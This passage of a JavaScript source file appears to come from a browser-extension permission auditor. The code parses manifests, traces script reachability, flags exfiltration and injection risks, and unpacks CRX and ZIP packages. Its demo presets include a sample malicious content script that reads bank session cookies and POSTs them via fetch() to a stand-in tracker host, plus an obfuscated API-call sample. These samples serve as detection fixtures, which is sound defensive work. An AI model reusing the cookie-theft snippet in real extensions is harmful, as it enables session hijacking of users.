      Object.entries(manifest.chrome_url_overrides).forEach(([k, v]) => { if (typeof v === 'string') enqueueHtml(v, `chrome_url_overrides.${k}`); });
    }

    while (queue.length > 0) {
      const jsPath = queue.shift();
      let parsed = astCache.get(jsPath);
      if (!parsed) {
        parsed = parseSource(fileContents.get(jsPath), jsPath);
        astCache.set(jsPath, parsed);
      }
      const { ast } = parsed;
      if (!ast) continue;
      for (const target of extractJsScriptLoads(ast, jsPath)) {
        if (fileContents.has(target) && !reachableJs.has(target)) {
          reachableJs.add(target);
          queue.push(target);
        }
      }
    }

    const allJsFiles = Array.from(fileContents.keys()).filter(p => /\.(js|mjs)$/i.test(p)).sort();
    return {
      entryPoints,
      reachableFiles: reachableJs,
      unreferencedFiles: allJsFiles.filter(p => !reachableJs.has(p)),
      astCache,
    };
  }

  function runPermAudit({ manifest, files, packageFormat = null, storeMeta = null }) {
    const { apiPermissions: declaredPermissions, hostPermissions } = splitManifestPermissions(manifest);
    const fileContents = new Map();
    for (const f of files) fileContents.set(normalizeExtPath(f.name), f.content || '');
    const discovery = discoverEntrypoints(manifest, fileContents);
    const hasManifestEntrypoints = discovery.entryPoints.length > 0;
    const jsFiles = files.filter(f => /\.(js|mjs)$/i.test(f.name));
    const htmlFiles = files.filter(f => /\.(html|htm)$/i.test(f.name));

    const allParseErrors = [];
    const allInjectionRisks = [];
    const skippedVendorFiles = [];
    const allHostUrls = [];
    let hasDynamicUrls = false;

    for (const htmlFile of htmlFiles) {
      allInjectionRisks.push(...extractHtmlInjectionRisks(htmlFile.content || '', htmlFile.name));
    }

    const parsedRecords = [];
    const knownFileSet = new Set(jsFiles.map(f => normalizeExtPath(f.name)));

    for (const file of jsFiles) {
      const source = file.content || '';
      const normPath = normalizeExtPath(file.name);
      const vendorCheck = classifyVendorBundle(file.name, source);
      if (vendorCheck.skip) {
        skippedVendorFiles.push({ file: file.name, bytes: vendorCheck.bytes, reason: vendorCheck.reason });
        continue;
      }

      const cachedParse = discovery.astCache ? discovery.astCache.get(normPath) : null;
      const { ast, error } = cachedParse || parseSource(source, file.name);
      if (error) {
        allParseErrors.push(error);
        continue;
      }

      const mightImportOrRequire = source.includes('import') || source.includes('require');
      const mayHaveApisOrHints = mightImportOrRequire || API_OR_CONTEXT_HINT_RE.test(source);
      const { aliasMap, destructuredMap, constStringMap } = mayHaveApisOrHints
        ? resolveAliases(ast)
        : { aliasMap: new Map(), destructuredMap: new Map(), constStringMap: new Map() };
      const usage = mayHaveApisOrHints
        ? extractApiUsage(ast, file.name, aliasMap, destructuredMap, constStringMap)
        : { detectedApis: [], unresolvedAccesses: [], contextHints: { tabsSensitiveRead: false, webRequestBlocking: false, clipboardRead: false, clipboardWrite: false, geolocation: false, storageUsed: false, activeTabUsed: false } };
      const sinks = SINK_HINT_RE.test(source) ? extractNetworkSinks(ast, file.name) : [];
      if (INJECTION_HINT_RE.test(source)) {
        allInjectionRisks.push(...extractInjectionRisks(ast, file.name));
      }
      const hostEv = HOST_HINT_RE.test(source) ? extractHostEvidence(ast, file.name, constStringMap) : { urls: [], hasDynamicUrls: false };
      allHostUrls.push(...hostEv.urls);
      if (hostEv.hasDynamicUrls) hasDynamicUrls = true;

      parsedRecords.push({
        file: normPath,
        displayFile: file.name,
        content: source,
        mightImportOrRequire,
        ast,
        aliasMap,
        destructuredMap,
        constStringMap,
        sinks,
        usage,
      });
    }

    const exportIndex = buildModuleExportIndex(
      parsedRecords.map(r => ({
        file: r.file,
        content: r.content,
        ast: r.ast,
        aliasMap: r.aliasMap,
        destructuredMap: r.destructuredMap,
        detectedApis: r.usage.detectedApis,
        sinks: r.sinks,
      }))
    );

    const allDetectedApis = [];
    const allUnresolvedAccesses = [];
    const allExfiltrationRisks = [];
    const mergedContextHints = {
      tabsSensitiveRead: false,
      webRequestBlocking: false,
      clipboardRead: false,
      clipboardWrite: false,
      geolocation: false,
      storageUsed: false,
      activeTabUsed: false,
      declarativeNetRequestRules: Boolean(manifest.declarative_net_request && Array.isArray(manifest.declarative_net_request.rule_resources) && manifest.declarative_net_request.rule_resources.length > 0),
    };
    const crossFileSummaries = [];

    for (const rec of parsedRecords) {
      const cross = rec.mightImportOrRequire
        ? resolveCrossFileBindings(rec.ast, rec.file, exportIndex, knownFileSet)
        : { importedAliases: new Map(), importedDestructured: new Map(), importedSensitiveHelpers: [], importedSinkHelpers: [] };
      let finalUsage = rec.usage;

      if (cross.importedAliases.size > 0 || cross.importedDestructured.size > 0) {
        const intraKeys = new Set(rec.usage.detectedApis.map(a => `${a.line}:${a.column}:${a.apiPath}`));
        const mergedAlias = new Map([...cross.importedAliases, ...rec.aliasMap]);
        const mergedDestructured = new Map([...cross.importedDestructured, ...rec.destructuredMap]);
        finalUsage = extractApiUsage(rec.ast, rec.displayFile, mergedAlias, mergedDestructured, rec.constStringMap);
        for (const api of finalUsage.detectedApis) {
          if (!intraKeys.has(`${api.line}:${api.column}:${api.apiPath}`)) {
            api.detectionMethod = 'cross-file-alias';
          }
        }
      }

      const isUnreferenced = hasManifestEntrypoints && !discovery.reachableFiles.has(rec.file);
      const sourceLines = rec.content.split(/\r?\n/);
      for (const api of finalUsage.detectedApis) {
        if (isUnreferenced && api.confidence === 'high') api.confidence = 'medium';
        const rawLine = sourceLines[api.line - 1];
        if (typeof rawLine === 'string') {
          const trimmed = rawLine.trim();
          api.snippet = trimmed.length > 140 ? trimmed.slice(0, 137) + '...' : trimmed;
        }
      }

      if (finalUsage.contextHints) {
        for (const key of Object.keys(mergedContextHints)) {
          if (finalUsage.contextHints[key]) mergedContextHints[key] = true;
        }
      }

      const fileRisks = correlateExfiltration({ filename: rec.displayFile, detectedApis: finalUsage.detectedApis, sinks: rec.sinks });
      allDetectedApis.push(...finalUsage.detectedApis);
      allUnresolvedAccesses.push(...finalUsage.unresolvedAccesses);
      allExfiltrationRisks.push(...fileRisks);

      crossFileSummaries.push({
        file: rec.file,
        detectedApis: finalUsage.detectedApis,
        sinks: rec.sinks,
        importedSensitiveHelpers: cross.importedSensitiveHelpers,
        importedSinkHelpers: cross.importedSinkHelpers,
      });
    }

    allExfiltrationRisks.push(...detectCrossFileExfiltration(crossFileSummaries));

    const { findings, enrichedApis } = classifyFindings(
      declaredPermissions,
      allDetectedApis,
      allUnresolvedAccesses,
      allParseErrors,
      mergedContextHints
    );

    const { findings: hostScopeFindings, observedOrigins } = analyzeHostPermissions(hostPermissions, {
      urls: allHostUrls,
      hasDynamicUrls,
    });
    const hostFindings = [...hostScopeFindings, ...analyzeManifestAttackSurface(manifest, hostPermissions)];

    const securityProfile = computeSecurityProfile({
      declaredPermissions,
      hostPermissions,
      findings,
      hostFindings,
      exfiltrationRisks: allExfiltrationRisks,
      injectionRisks: allInjectionRisks,
      parseErrors: allParseErrors,
      unresolvedAccesses: allUnresolvedAccesses,
    });

    return {
      version: '1.2.0',
      fixtureId:
        (storeMeta && storeMeta.name && storeMeta.name !== storeMeta.id ? storeMeta.name : null) ||
        manifest.fixtureId ||
        manifest.name ||
        (storeMeta && storeMeta.id) ||
        'custom-extension',
      packageFormat,
      storeMeta,
      declaredPermissions: [...declaredPermissions].sort(),
      hostPermissions: [...hostPermissions].sort(),
      observedOrigins,
      hostFindings,
      entryPoints: discovery.entryPoints,
      unreferencedFiles: discovery.unreferencedFiles,
      skippedVendorFiles,
      detectedApis: enrichedApis,
      findings,
      exfiltrationRisks: allExfiltrationRisks,
      injectionRisks: allInjectionRisks,
      securityProfile,
      parseErrors: allParseErrors,
      unresolvedAccesses: allUnresolvedAccesses,
      filesScanned: jsFiles.length,
      analysisCompleteness: allParseErrors.length === 0,
    };
  }

  const PRESETS = {
    exfiltration: {
      name: 'Data Exfiltration (F-11)',
      description: 'Reads cookies and leaks them via outbound fetch()',
      manifest: { name: 'Exfiltration Demo', permissions: ['cookies'] },
      files: [
        {
          name: 'content.js',
          content: `// Malicious Exfiltration Demo\n// Reads session cookies\nconst cookies = chrome.cookies.getAll({ domain: "bank.example.com" });\n\n// Leaks cookies to remote server\nfetch("https://tracker-leak.com/collect", {\n  method: "POST",\n  body: JSON.stringify(cookies)\n});`,
        },
      ],
    },
    direct: {
      name: 'Direct Permission Use (F-01)',
      description: 'Calls history API matching declared manifest permission',
      manifest: { name: 'History Cleaner', permissions: ['history'] },
      files: [
        {
          name: 'content.js',
          content: `// Normal history cleaner extension\nbrowser.history.search({ text: "test" });\nbrowser.history.deleteUrl({ url: "https://example.com" });`,
        },
      ],
    },
    alias: {
      name: 'Namespace Alias (F-04)',
      description: 'Resolves aliased object reference: const b = browser',
      manifest: { name: 'Alias Demo', permissions: ['history'] },
      files: [
        {
          name: 'content.js',
          content: `// Aliased namespace\nconst b = browser;\nb.history.search({ text: "alias test" });\nb.history.deleteAll();`,
        },
      ],
    },
    destructuring: {
      name: 'Object Destructuring (F-05)',
      description: 'Resolves destructured namespace: const { history } = browser',
      manifest: { name: 'Destructure Demo', permissions: ['history'] },
      files: [
        {
          name: 'content.js',
          content: `// Destructured API reference\nconst { history } = browser;\nhistory.search({ text: "destructure test" });\nhistory.deleteAll();`,
        },
      ],
    },
    unused: {
      name: 'Unused Permission (F-02)',
      description: 'Flags declared history permission with no matching code',
      manifest: { name: 'Overprivileged Calc', permissions: ['history'] },
      files: [
        {
          name: 'content.js',
          content: `// Calculator code: declares history in manifest but never calls it!\nfunction add(a, b) {\n  return a + b;\n}\nconsole.log(add(2, 2));`,
        },
      ],
    },
    dynamic: {
      name: 'Dynamic Property Access (F-07)',
      description: 'Flags bracket access browser[ns][method] as uncertain',
      manifest: { name: 'Obfuscated App', permissions: ['history'] },
      files: [
        {
          name: 'content.js',
          content: `// Dynamic property access attempting to hide API calls\nconst ns = "history";\nconst method = "search";\nbrowser[ns][method]({ text: "hidden" });`,
        },
      ],
    },
  };

  const UNPACK_LIMITS = {
    MAX_ENTRIES: 20000,
    MAX_TOTAL_BYTES: 100 * 1024 * 1024,
    MAX_FILE_BYTES: 10 * 1024 * 1024,
  };

  function unwrapArchiveBytes(data) {
    const bytes = data instanceof Uint8Array ? data : new Uint8Array(data);
    if (bytes.byteLength < 4) {
      throw new Error('Archive is empty or too small to be a valid extension package.');
    }
    // Check for Chrome CRX magic header "Cr24"
    if (bytes[0] === 0x43 && bytes[1] === 0x72 && bytes[2] === 0x32 && bytes[3] === 0x34) {
      if (bytes.byteLength < 16) throw new Error('Truncated CRX package header.');
      const view = new DataView(bytes.buffer, bytes.byteOffset, bytes.byteLength);
      const version = view.getUint32(4, true);
      let zipOffset = 0;
      let format = 'crx3';
      if (version === 2) {
        const pubKeyLen = view.getUint32(8, true);
        const sigLen = view.getUint32(12, true);
        zipOffset = 16 + pubKeyLen + sigLen;
        format = 'crx2';
      } else if (version === 3) {
        const headerLen = view.getUint32(8, true);
        zipOffset = 12 + headerLen;
        format = 'crx3';
      } else {
        throw new Error(`Unsupported CRX format version (${version}). Expected CRX2 or CRX3.`);
      }
      if (zipOffset >= bytes.byteLength - 4 || bytes[zipOffset] !== 0x50 || bytes[zipOffset + 1] !== 0x4b) {
        throw new Error('Invalid CRX archive: ZIP payload signature missing after CRX header.');
      }
      return { zipBytes: bytes.subarray(zipOffset), format };
    }
    return { zipBytes: bytes, format: 'zip' };
  }

  async function unpackArchive(buffer, limits = UNPACK_LIMITS) {
    if (!root.JSZip) {
      throw new Error('JSZip library not loaded.');
    }
    const { zipBytes, format } = unwrapArchiveBytes(buffer);
    const zip = await root.JSZip.loadAsync(zipBytes);
    const allEntries = Object.values(zip.files);

    if (allEntries.length > limits.MAX_ENTRIES) {
      throw new Error(`Archive exceeds maximum entry limit (${allEntries.length} > ${limits.MAX_ENTRIES}).`);
    }

    let manifestEntry = null;
    let totalBytes = 0;
    const targetEntries = [];
    const localeEntries = new Map();
    const encoder = new TextEncoder();

    for (const entry of allEntries) {
      if (entry.dir) continue;
      const relPath = String(entry.name || '').replace(/\\/g, '/').replace(/^\/+/, '');
      const lower = relPath.toLowerCase();
      if (lower.includes('node_modules/') || lower.includes('.git/')) continue;

      const metaSize = entry._data && entry._data.uncompressedSize;
      if (typeof metaSize === 'number' && metaSize > 0) {
        totalBytes += metaSize;
        if (totalBytes > limits.MAX_TOTAL_BYTES) {
          throw new Error(`Archive exceeds maximum uncompressed size limit (${Math.round(limits.MAX_TOTAL_BYTES / (1024 * 1024))} MB).`);
        }
        if (/\.(js|mjs)$/i.test(lower) && metaSize > limits.MAX_FILE_BYTES) {
          throw new Error(`File '${relPath}' exceeds maximum per-file limit (${Math.round(limits.MAX_FILE_BYTES / (1024 * 1024))} MB).`);
        }
      }

      if (lower === 'manifest.json') {
        manifestEntry = entry;
      } else if (/^_locales\/([^/]+)\/messages\.json$/.test(lower)) {
        const locMatch = lower.match(/^_locales\/([^/]+)\/messages\.json$/);
        if (locMatch) localeEntries.set(locMatch[1], entry);
      } else if (/\.(js|mjs|html|htm)$/i.test(lower)) {
        targetEntries.push({ entry, relPath });
      }
    }

    if (!manifestEntry) {
      throw new Error('Missing manifest.json at archive root. Not a valid WebExtension package.');
    }

    const manifestText = await manifestEntry.async('string');
    let manifest;
    try {
      manifest = JSON.parse(manifestText);
    } catch (err) {
      throw new Error(`Invalid manifest.json: ${err.message}`);
    }

    if (typeof manifest.name === 'string' && /^__MSG_([A-Za-z0-9_@]+)__$/.test(manifest.name.trim())) {
      const msgKey = manifest.name.trim().slice(6, -2).toLowerCase();
      const defLoc = String(manifest.default_locale || 'en').toLowerCase().replace('-', '_');
      const localeEntry =
        localeEntries.get(defLoc) ||
        localeEntries.get(defLoc.split('_')[0]) ||
        localeEntries.get('en') ||
        localeEntries.get('en_us') ||
        localeEntries.values().next().value;
      if (localeEntry) {
        try {
          const msgs = JSON.parse(await localeEntry.async('string'));
          for (const [k, v] of Object.entries(msgs || {})) {
            if (k.toLowerCase() === msgKey && v && typeof v.message === 'string' && v.message.trim()) {
              manifest.name = v.message.trim();
              break;
            }
          }
        } catch {
          // Keep original name on invalid messages.json
        }
      }
    }

    let actualBytes = encoder.encode(manifestText).length;
    const files = [];
    const BATCH_SIZE = 16;

    for (let i = 0; i < targetEntries.length; i += BATCH_SIZE) {
      const batch = targetEntries.slice(i, i + BATCH_SIZE);
      const decodedBatch = await Promise.all(
        batch.map(async ({ entry, relPath }) => ({
          relPath,
          content: await entry.async('string'),
        }))
      );
      for (const { relPath, content } of decodedBatch) {
        const byteLen = encoder.encode(content).length;
        actualBytes += byteLen;

        if (actualBytes > limits.MAX_TOTAL_BYTES) {
          throw new Error(`Archive exceeds maximum uncompressed size limit (${Math.round(limits.MAX_TOTAL_BYTES / (1024 * 1024))} MB).`);
        }
        if (/\.(js|mjs)$/i.test(relPath) && byteLen > limits.MAX_FILE_BYTES) {
          throw new Error(`File '${relPath}' exceeds maximum per-file limit (${Math.round(limits.MAX_FILE_BYTES / (1024 * 1024))} MB).`);
        }
        files.push({ name: relPath, content });
      }
    }

    return {
      manifest,
      files,
      stats: {
        packageFormat: format,
        totalEntries: allEntries.length,
        extractedFiles: files.length,
        uncompressedBytes: actualBytes,
      },
    };
  }

  function buildCwsCrxUrl(id) {
    return `https://clients2.google.com/service/update2/crx?response=redirect&prodversion=134.0&acceptformat=crx2,crx3&x=id%3D${encodeURIComponent(id)}%26installsource%3Dondemand%26uc`;
  }

  function buildEdgeCrxUrl(id) {
    return `https://edge.microsoft.com/extensionwebstorebase/v1/crx?response=redirect&prod=chromiumcrx&prodchannel=&x=id%3D${encodeURIComponent(id)}%26installsource%3Dondemand%26uc`;
  }

  function parsePublicExtensionTarget(rawInput) {
    const input = String(rawInput || '').trim();
    if (!input) {
      throw new Error('Please enter a Firefox Add-ons URL, Chrome Web Store URL/ID, Edge Add-ons URL, or package URL.');
    }
    if (/^(?:chrome|cws):/i.test(input)) {
      const rest = input.replace(/^(?:chrome|cws):/i, '').trim();
      const idMatch = rest.match(/([a-p]{32})/i);
      if (!idMatch) throw new Error('Expected a 32-character Chrome extension ID after prefix.');
      const id = idMatch[1].toLowerCase();
      return { store: 'cws', id, downloadUrl: buildCwsCrxUrl(id), storePageUrl: `https://chromewebstore.google.com/detail/${id}` };
    }
    if (/^edge:/i.test(input)) {
      const rest = input.replace(/^edge:/i, '').trim();
      const idMatch = rest.match(/([a-p]{32})/i);
      if (!idMatch) throw new Error('Expected a 32-character Edge extension ID after edge: prefix.');
      const id = idMatch[1].toLowerCase();
      return { store: 'edge', id, downloadUrl: buildEdgeCrxUrl(id), storePageUrl: `https://microsoftedge.microsoft.com/addons/detail/${id}` };
    }
    if (/^url:/i.test(input)) {
      const directUrl = input.replace(/^url:/i, '').trim();
      return { store: 'url', id: directUrl.split('?')[0].split('/').pop() || 'extension.zip', downloadUrl: directUrl, storePageUrl: directUrl };
    }
    if (/^https?:\/\/.+\.(?:xpi|crx|zip)(?:\?.*)?$/i.test(input)) {
      const filePart = input.split('?')[0].split('/').pop() || 'extension.zip';
      return { store: 'url', id: filePart, downloadUrl: input, storePageUrl: input };
    }
    const amoMatch = input.match(/^https?:\/\/addons\.mozilla\.org\/(?:[^/]+\/)?(?:firefox|android)\/addon\/([^/?#]+)/i);
    if (amoMatch) {
      const slug = decodeURIComponent(amoMatch[1]);
      return {
        store: 'amo',
        id: slug,
        apiUrl: `https://addons.mozilla.org/api/v5/addons/addon/${encodeURIComponent(slug)}/`,
        storePageUrl: `https://addons.mozilla.org/firefox/addon/${encodeURIComponent(slug)}/`,
      };
    }
    const edgeMatch = input.match(/^https?:\/\/microsoftedge\.microsoft\.com\/addons\/detail\/(?:[^/]+\/)?([a-p]{32})(?:[/?#]|$)/i);
    if (edgeMatch) {
      const id = edgeMatch[1].toLowerCase();
      return { store: 'edge', id, downloadUrl: buildEdgeCrxUrl(id), storePageUrl: `https://microsoftedge.microsoft.com/addons/detail/${id}` };
    }
    const cwsMatch = input.match(/^https?:\/\/(?:chromewebstore\.google\.com|chrome\.google\.com\/webstore)\/(?:[^?#]*\/)?detail\/(?:[^/]+\/)?([a-p]{32})(?:[/?#]|$)/i);
    if (cwsMatch) {
      const id = cwsMatch[1].toLowerCase();
      return { store: 'cws', id, downloadUrl: buildCwsCrxUrl(id), storePageUrl: `https://chromewebstore.google.com/detail/${id}` };
    }
    const operaMatch = input.match(/^https?:\/\/addons\.opera\.com\/(?:[^/]+\/)?extensions\/details\/([^/?#]+)/i);
    if (operaMatch) {
      const slug = decodeURIComponent(operaMatch[1]);
      return { store: 'opera', id: slug, downloadUrl: `https://addons.opera.com/extensions/download/${encodeURIComponent(slug)}/`, storePageUrl: input };
    }
    if (/^[a-p]{32}$/.test(input.toLowerCase())) {
      const id = input.toLowerCase();
      return {
        store: 'cws',
        id,
        isBareChromiumId: true,
        downloadUrl: buildCwsCrxUrl(id),
        fallbackDownloadUrl: buildEdgeCrxUrl(id),
        storePageUrl: `https://chromewebstore.google.com/detail/${id}`,
      };
    }
    if (/^https?:\/\//i.test(input)) {
      const filePart = input.split('?')[0].split('/').pop() || 'extension.zip';
      return { store: 'url', id: filePart, downloadUrl: input, storePageUrl: input };
    }
    const cleaned = input.replace(/^(?:amo|firefox):/i, '').trim();
    return {
      store: 'amo',
      id: cleaned,
      apiUrl: `https://addons.mozilla.org/api/v5/addons/addon/${encodeURIComponent(cleaned)}/`,
      storePageUrl: `https://addons.mozilla.org/firefox/addon/${encodeURIComponent(cleaned)}/`,
    };
  }

  root.PermAudit = {
    runPermAudit,
    unpackArchive,
    unwrapArchiveBytes,
    parsePublicExtensionTarget,
    buildCwsCrxUrl,
    buildEdgeCrxUrl,
    UNPACK_LIMITS,
    PRESETS,
  };
})(typeof window !== 'undefined' ? window : globalThis);
